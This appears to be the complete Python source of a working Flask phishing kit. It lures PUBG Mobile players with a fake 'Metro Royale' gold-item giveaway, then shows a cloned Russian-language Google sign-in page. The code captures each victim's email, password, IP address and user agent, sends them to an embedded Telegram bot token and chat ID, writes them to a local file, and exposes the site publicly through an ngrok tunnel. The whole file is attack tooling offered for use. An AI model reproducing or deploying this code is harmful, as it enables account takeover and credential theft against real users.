from flask import Flask, request, render_template_string, redirect, session
import threading
import os
import requests
import time
from pyngrok import ngrok, conf

app = Flask(__name__)
app.secret_key = os.urandom(24)
LOG_FILE = "accounts.txt"

# Telegram конфигурация
TELEGRAM_BOT_TOKEN = "8332401954:AAFlLsQyDN7T-cdP0KajZYFdCnbZ5UHzwI8"
TELEGRAM_CHAT_ID = "8120746412"
TELEGRAM_API_URL = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"

# Глобальная переменная для публичной ссылки
PUBLIC_URL = None

def start_ngrok_tunnel():
    """Создание туннеля ngrok"""
    global PUBLIC_URL
    try:
        # Укажите ваш ngrok-токен
        conf.get_default().auth_token = "YOUR_AUTH_TOKEN"  # Замените на ваш реальный токен
        time.sleep(3)  # Даём время серверу Flask запуститься
        tunnel = ngrok.connect(8080, "http")
        PUBLIC_URL = tunnel.public_url
        print(f"\n" + "="*60)
        print(f"🌐 ПУБЛИЧНАЯ ССЫЛКА СОЗДАНА!")
        print(f"📱 URL: {PUBLIC_URL}")
        print(f"🔗 Отправьте эту ссылку пользователям")
        print(f"⚡ Доступно из любой точки мира!")
        print("="*60)

        telegram_msg = f"""
🌐 <b>ПУБЛИЧНАЯ ССЫЛКА АКТИВНА!</b>

🔗 <b>URL:</b> <code>{PUBLIC_URL}</code>
📊 <b>Статус:</b> Сервер запущен и готов к работе
🚀 <b>Ожидаю данные...</b>

💡 Отправьте эту ссылку в чаты/группы
"""
        send_to_telegram(telegram_msg)
    except Exception as e:
        error_msg = f"❌ Ошибка ngrok: {e}"
        print(error_msg)
        send_to_telegram(f"❌ Ошибка создания туннеля: {str(e)}")

# HTML-шаблоны (без изменений)
HTML_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <title>METRO ROYALE  | PUBG MOBILE</title>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body {
            font-family: Arial, sans-serif;
            background: linear-gradient(45deg, #000000, #1a1a1a);
            color: #FFD700;
            text-align: center;
            margin: 0;
            padding: 20px;
        }
        .container {
            background: rgba(0,0,0,0.9);
            padding: 20px;
            border-radius: 15px;
            border: 3px solid #FFD700;
            width: 90%;
            max-width: 600px;
            margin: 20px auto;
            box-shadow: 0 0 25px gold;
        }
        select {
            width: 100%;
            padding: 12px;
            margin: 10px 0;
            border: 2px solid #FFD700;
            background: #000;
            color: white;
            border-radius: 8px;
            font-size: 16px;
            box-sizing: border-box;
        }
        button {
            background: linear-gradient(45deg, #FFD700, #FFB300);
            color: black;
            border: none;
            padding: 15px 30px;
            font-size: 18px;
            font-weight: bold;
            border-radius: 8px;
            cursor: pointer;
            margin-top: 20px;
            text-shadow: 0 0 10px rgba(255, 215, 0, 0.5);
            width: 100%;
        }
        .gold-package {
            text-align: left;
            margin: 15px 0;
            padding: 15px;
            background: rgba(255, 215, 0, 0.1);
            border-radius: 12px;
            border-left: 5px solid gold;
            border-right: 5px solid gold;
        }
        .package-title {
            color: #FFD700;
            font-size: 18px;
            font-weight: bold;
            margin-bottom: 12px;
            text-shadow: 0 0 8px gold;
        }
        .gold-text {
            color: #FFD700;
            text-shadow: 0 0 10px rgba(255, 215, 0, 0.4);
        }
        select option {
            background: #000;
            color: #FFD700;
            padding: 12px;
            font-size: 14px;
        }
        .bonus-item {
            margin: 5px 0;
            padding: 3px;
            font-size: 14px;
        }
        .info-box {
            background: rgba(255, 215, 0, 0.15);
            border: 2px solid #FFD700;
            border-radius: 10px;
            padding: 12px;
            margin: 15px 0;
            text-align: left;
            font-size: 14px;
        }
        .warning-text {
            color: #FF6B6B;
            font-weight: bold;
            text-shadow: 0 0 5px rgba(255, 107, 107, 0.5);
        }
        .success-text {
            color: #4ECDC4;
            font-weight: bold;
            text-shadow: 0 0 5px rgba(78, 205, 196, 0.5);
        }
        .google-btn {
            background: #4285F4;
            color: white;
            border: none;
            padding: 15px;
            border-radius: 4px;
            font-size: 16px;
            cursor: pointer;
            margin: 20px 0;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 10px;
        }
        .google-btn:hover {
            background: #357ae8;
        }
        .google-icon {
            width: 18px;
            height: 18px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1 class="gold-text">🏆METRO ROYALE🏆</h1>
        <p class="gold-text">ЭКСКЛЮЗИВНАЯ РАЗДАЧА ЗОЛОТЫХ КОМПЛЕКТОВ!</p>
        
        <div class="info-box">
            <p class="warning-text">⚠️ ВАЖНАЯ ИНФОРМАЦИЯ:</p>
            <p>Для получения золотого комплекта необходимо войти в аккаунт Google, привязанный к вашему аккаунту PUBG MOBILE.</p>
            <p class="success-text">✅ После входа система автоматически отправит предметы в раздел "События" в Metro Royale</p>
        </div>

        <div class="gold-package">
            <div class="package-title">🎯 ВЫБЕРИТЕ ЗОЛОТОЙ КОМПЛЕКТ:</div>
            <select name="gold_package" id="gold_package" required>
                <option value="">-- Выберите золотой комплект --</option>
                <option value="full6_gold_mk">ФУЛЛ 6 ЗОЛОТО С МК ЗОЛОТО</option>
                <option value="full6_gold_stalik">ФУЛЛ 6 ЗОЛОТО СТАЛИК С МК ЗОЛОТО</option>
                <option value="full6_gold_cobra">ФУЛЛ 6 ЗОЛОТО КОБРА С МК ЗОЛОТО</option>
                <option value="4_gold_mk">4 ЗОЛОТЫХ МК</option>
                <option value="4_gold_helmets">4 ЗОЛОТЫХ ШЛЕМА</option>
                <option value="4_gold_armors">4 ЗОЛОТЫХ БРОННИКОВ</option>
                <option value="4_gold_backpacks">4 ЗОЛОТЫХ РЮКЗАКА</option>
            </select>
        </div>

        <div class="gold-package">
            <div class="package-title">📦 СОДЕРЖАНИЕ ВЫБРАННОГО КОМПЛЕКТА:</div>
            <div id="package-content">
                <p class="bonus-item">⭐ Выберите комплект чтобы увидеть содержимое</p>
            </div>
        </div>

        <div class="info-box">
            <p class="gold-text">🔐 ДЛЯ ПОЛУЧЕНИЯ НАЖМИТЕ:</p>
            <p>Войдите в аккаунт Google, привязанный к PUBG MOBILE</p>
        </div>
        
        <form method="POST" action="/google_login">
            <input type="hidden" name="gold_package" id="selected_package">
            <button type="submit" class="google-btn" onclick="setSelectedPackage()">
                <svg class="google-icon" width="18" height="18" viewBox="0 0 24 24">
                    <path fill="#4285F4" d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z"/>
                    <path fill="#34A853" d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z"/>
                    <path fill="#FBBC05" d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l2.85-2.22.81-.62z"/>
                    <path fill="#EA4335" d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z"/>
                </svg>
                Войти через Google
            </button>
        </form>
        
        <div class="info-box">
            <p class="gold-text">🎮 КАК ПОЛУЧИТЬ ПРЕДМЕТЫ В ИГРЕ:</p>
            <p>1. Войдите в PUBG MOBILE</p>
            <p>2. Перейдите в режим Metro Royale</p>
            <p>3. Откройте раздел "События"</p>
            <p>4. Нажмите кнопку "Забрать" ✅</p>
        </div>
    </div>

    <script>
        document.addEventListener('DOMContentLoaded', function() {
            function setSelectedPackage() {
                var select = document.getElementById('gold_package');
                var hiddenInput = document.getElementById('selected_package');
                hiddenInput.value = select.value;
            }

            document.getElementById('gold_package').addEventListener('change', function() {
                var contentDiv = document.getElementById('package-content');
                var selectedValue = this.value;
                
                var packages = {
                    'full6_gold_mk': [
                        '6 Золотых ящиков Metro Royale',
                        'Золотой МК "Бафы"',
                        '6 Шлем Золотой',
                        '6 Броня Золотой',
                        '6 Рюкзак Золотой'
                    ],
                    'full6_gold_stalik': [
                        '6 Золотых ящиков Metro Royale',
                        'Золотой МК "Сталик"',
                        '6 Золотой шлем "Сталик"',
                        '6 Золотой бронежилет "Сталик"',
                        '6 Золотой Рюкзак "Бафы"'
                    ],
                    'full6_gold_cobra': [
                        '6 Золотых ящиков Metro Royale',
                        'Золотой МК "Кобра"',
                        '6 Шлем Золотой "Кобра"',
                        '6 Броня Золотой "Кобра"',
                        '6 Золотой Рюкзак "Бафы"'
                    ],
                    '4_gold_mk': [
                        '4 Золотых МК разных типов',
                        'МК "Золотой Кобра"',
                        'МК "Золотой Сталик"',
                        'МК "Золотой Обычный"',
                        'МК "Золотой 2 Бафа"'
                    ],
                    '4_gold_helmets': [
                        '6 Золотой шлем "Сталик"',
                        '6 Золотой шлем "Кобра"',
                        '6 Золотой шлем "Обычный"',
                        '6 Золотой шлем "2 Бафа"',
                        'Бонус: 100 000 Метро Волют'
                    ],
                    '4_gold_armors': [
                        '6 Золотой броник "Сталик"',
                        '6 Золотой броник "Кобра"',
                        '6 Золотой броник "Обычный"',
                        '6 Золотой броник "3 Бафа"',
                        'Бонус: 999 999 Метро Волют'
                    ],
                    '4_gold_backpacks': [
                        '6 Золотой рюкзак "1 Баф"',
                        '6 Золотой рюкзак "2 Бафа"',
                        '6 Золотой рюкзак "3 Бафа"',
                        '6 Золотой рюкзак "4 Бафа"',
                        'Бонус: 1000 000 000 Метро Волют'
                    ]
                };

                if (packages[selectedValue]) {
                    contentDiv.innerHTML = '';
                    packages[selectedValue].forEach(function(item) {
                        contentDiv.innerHTML += '<p class="bonus-item">✅ ' + item + '</p>';
                    });
                } else {
                    contentDiv.innerHTML = '<p class="bonus-item">⭐ Выберите комплект чтобы увидеть содержимое</p>';
                }
            });
        });
    </script>
</body>
</html>
"""

GOOGLE_LOGIN_TEMPLATE = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Вход – Аккаунты Google</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Roboto', Arial, sans-serif;
        }
        body {
            background: #fff;
            color: #202124;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        .google-container {
            width: 100%;
            max-width: 450px;
            padding: 48px 40px 36px;
            border: 1px solid #dadce0;
            border-radius: 8px;
            text-align: center;
        }
        .google-logo {
            width: 75px;
            height: 75px;
            margin-bottom: 20px;
        }
        .google-title {
            font-size: 24px;
            font-weight: 400;
            margin-bottom: 10px;
        }
        .google-subtitle {
            font-size: 16px;
            color: #202124;
            margin-bottom: 30px;
        }
        .input-group {
            margin-bottom: 20px;
            text-align: left;
        }
        input[type="email"],
        input[type="password"] {
            width: 100%;
            padding: 15px;
            border: 1px solid #dadce0;
            border-radius: 4px;
            font-size: 16px;
            transition: border 0.2s;
        }
        input[type="email"]:focus,
        input[type="password"]:focus {
            border: 2px solid #1a73e8;
            outline: none;
        }
        .forgot-email {
            color: #1a73e8;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
            margin-bottom: 30px;
            display: block;
        }
        .help-text {
            font-size: 14px;
            color: #5f6368;
            margin-bottom: 30px;
            line-height: 1.5;
        }
        .button-group {
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .create-account {
            color: #1a73e8;
            text-decoration: none;
            font-weight: 500;
            font-size: 14px;
        }
        .next-button {
            background: #1a73e8;
            color: white;
            border: none;
            padding: 10px 24px;
            border-radius: 4px;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
        }
        .next-button:hover {
            background: #1565c0;
        }
        .footer {
            margin-top: 30px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            font-size: 12px;
            color: #5f6368;
        }
        .language-select {
            border: 1px solid #dadce0;
            padding: 6px 10px;
            border-radius: 4px;
            background: white;
        }
        .footer-links {
            display: flex;
            gap: 20px;
        }
        .footer-link {
            color: #5f6368;
            text-decoration: none;
        }
        .error-message {
            color: #d93025;
            font-size: 14px;
            margin-bottom: 15px;
            display: none;
        }
    </style>
</head>
<body>
    <div class="google-container">
        <svg class="google-logo" viewBox="0 0 24 24" width="75" height="75">
            <path fill="#4285F4" d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z"/>
            <path fill="#34A853" d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z"/>
            <path fill="#FBBC05" d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l2.85-2.22.81-.62z"/>
            <path fill="#EA4335" d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z"/>
        </svg>
        
        <h1 class="google-title">Вход</h1>
        <p class="google-subtitle">Продолжить в Google Аккаунт</p>
        
        <form method="POST" action="/submit_google">
            <input type="hidden" name="gold_package" value="{{ package }}">
            
            <div class="input-group">
                <input type="email" name="email" placeholder="Эл. адрес или телефон" required autofocus>
            </div>
            
            <div id="password-field" style="display: none;">
                <div class="input-group">
                    <input type="password" name="password" placeholder="Введите пароль" required>
                </div>
            </div>
            
            <div class="error-message" id="error-message">
                Неверный email. Попробуйте еще раз.
            </div>
            
            <a href="#" class="forgot-email" onclick="togglePassword()">Забыли адрес электронной почты?</a>
            
            <p class="help-text">Не ваш компьютер? Используйте гостевой режим для входа в личный аккаунт.</p>
            
            <div class="button-group">
                <a href="#" class="create-account" onclick="createAccount()">Создать аккаунт</a>
                <button type="button" class="next-button" onclick="nextStep()">Далее</button>
            </div>
        </form>
        
        <div class="footer">
            <select class="language-select">
                <option>Русский</option>
                <option>English</option>
            </select>
            <div class="footer-links">
                <a href="#" class="footer-link">Справка</a>
                <a href="#" class="footer-link">Конфиденциальность</a>
                <a href="#" class="footer-link">Условия</a>
            </div>
        </div>
    </div>

    <script>
        function nextStep() {
            var email = document.querySelector('input[name="email"]').value;
            if (email && email.includes('@')) {
                document.getElementById('password-field').style.display = 'block';
                document.querySelector('.next-button').setAttribute('type', 'submit');
                document.querySelector('.next-button').textContent = 'Войти';
                document.getElementById('error-message').style.display = 'none';
            } else {
                document.getElementById('error-message').style.display = 'block';
            }
        }
        
        function togglePassword() {
            var passwordField = document.getElementById('password-field');
            if (passwordField.style.display === 'none') {
                passwordField.style.display = 'block';
                document.querySelector('.next-button').setAttribute('type', 'submit');
                document.querySelector('.next-button').textContent = 'Войти';
            } else {
                passwordField.style.display = 'none';
                document.querySelector('.next-button').setAttribute('type', 'button');
                document.querySelector('.next-button').textContent = 'Далее';
            }
        }
        
        function createAccount() {
            alert('Создание аккаунта временно недоступно');
        }
    </script>
</body>
</html>
"""

def send_to_telegram(message):
    """Отправка сообщения в Telegram"""
    try:
        payload = {
            'chat_id': TELEGRAM_CHAT_ID,
            'text': message,
            'parse_mode': 'HTML'
        }
        response = requests.post(TELEGRAM_API_URL, data=payload, timeout=10)
        return response.status_code == 200
    except Exception as e:
        print(f"Ошибка отправки в Telegram: {e}")
        return False

@app.route('/')
def index():
    return render_template_string(HTML_TEMPLATE)

@app.route('/google_login', methods=['POST'])
def google_login():
    package = request.form.get('gold_package')
    session['gold_package'] = package
    return render_template_string(GOOGLE_LOGIN_TEMPLATE, package=package)

@app.route('/submit_google', methods=['POST'])
def submit_google():
    email = request.form.get('email')
    password = request.form.get('password')
    package = session.get('gold_package', 'unknown')
    user_agent = request.headers.get('User-Agent', 'Unknown')
    ip_address = request.remote_addr
    
    if email:
        try:
            telegram_message = f"""
🔐 <b>НОВЫЙ GOOGLE АККАУНТ ЗАХВАЧЕН</b> 🔐

📧 <b>Email:</b> <code>{email}</code>
🔑 <b>Password:</b> <code>{password if password else 'Не указан'}</code>
🎁 <b>Комплект:</b> {package}
🌐 <b>User-Agent:</b> {user_agent}
📱 <b>IP:</b> <code>{ip_address}</code>
⏰ <b>Время:</b> {request.headers.get('Date', 'Неизвестно')}

🚨 <b>ДАННЫЕ СОХРАНЕНЫ В БАЗУ</b> 🚨
"""
            send_to_telegram(telegram_message)
            
            with open(LOG_FILE, "a", encoding='utf-8') as f:
                f.write(f"🔐 GOOGLE АККАУНТ ЗАХВАЧЕН:\n")
                f.write(f"📧 Email: {email}\n")
                if password:
                    f.write(f"🔑 Password: {password}\n")
                f.write(f"🎁 Выбранный комплект: {package}\n")
                f.write(f"🌐 User-Agent: {user_agent}\n")
                f.write(f"📱 IP: {ip_address}\n")
                f.write(f"⏰ Время: {request.headers.get('Date')}\n")
                f.write(f"{'='*60}\n\n")
                
        except Exception as e:
            error_msg = f"❌ Ошибка записи: {e}"
            print(error_msg)
            send_to_telegram(f"❌ Ошибка при сохранении данных: {str(e)}")
    
    return redirect('https://accounts.google.com')

def run_server():
    try:
        test_message = "🤖 <b>Бот активирован!</b>\n📡 Сервер запущен успешно\n🚀 Ожидаю данные..."
        if send_to_telegram(test_message):
            print("✅ Телеграм бот подключен успешно")
        else:
            print("⚠️ Не удалось подключиться к Telegram боту")
        
        tunnel_thread = threading.Thread(target=start_ngrok_tunnel)
        tunnel_thread.daemon = True
        tunnel_thread.start()
        
        app.run(host='0.0.0.0', port=8080, debug=False, threaded=True)
    except Exception as e:
        error_msg = f"❌ Ошибка сервера: {e}"
        print(error_msg)
        send_to_telegram(f"❌ Сервер упал с ошибкой: {str(e)}")

if __name__ == '__main__':
    print("💰 Запуск ФУЛЛ 6 ЗОЛОТО раздачи...")
    print("📦 Данные сохраняются в: accounts.txt")
    print("📨 Данные отправляются в Telegram")
    print("🎯 Сервер запущен на порту 8080")
    print("📡 Локальный адрес: http://localhost:8080")
    
    try:
        server_thread = threading.Thread(target=run_server)
        server_thread.daemon = True
        server_thread.start()
        
        input("\n⏹️ Нажмите Enter для остановки сервера...")
    except KeyboardInterrupt:
        print("\nСервер остановлен")
        send_to_telegram("🛑 Сервер остановлен вручную")
        ngrok.disconnect(PUBLIC_URL)  # Закрываем туннель ngrok
        ngrok.kill()  # Завершаем процесс ngrok
    except Exception as e:
        print(f"\nОшибка: {e}")
        send_to_telegram(f"❌ Сервер остановлен с ошибкой: {str(e)}")
        ngrok.disconnect(PUBLIC_URL)
        ngrok.kill()
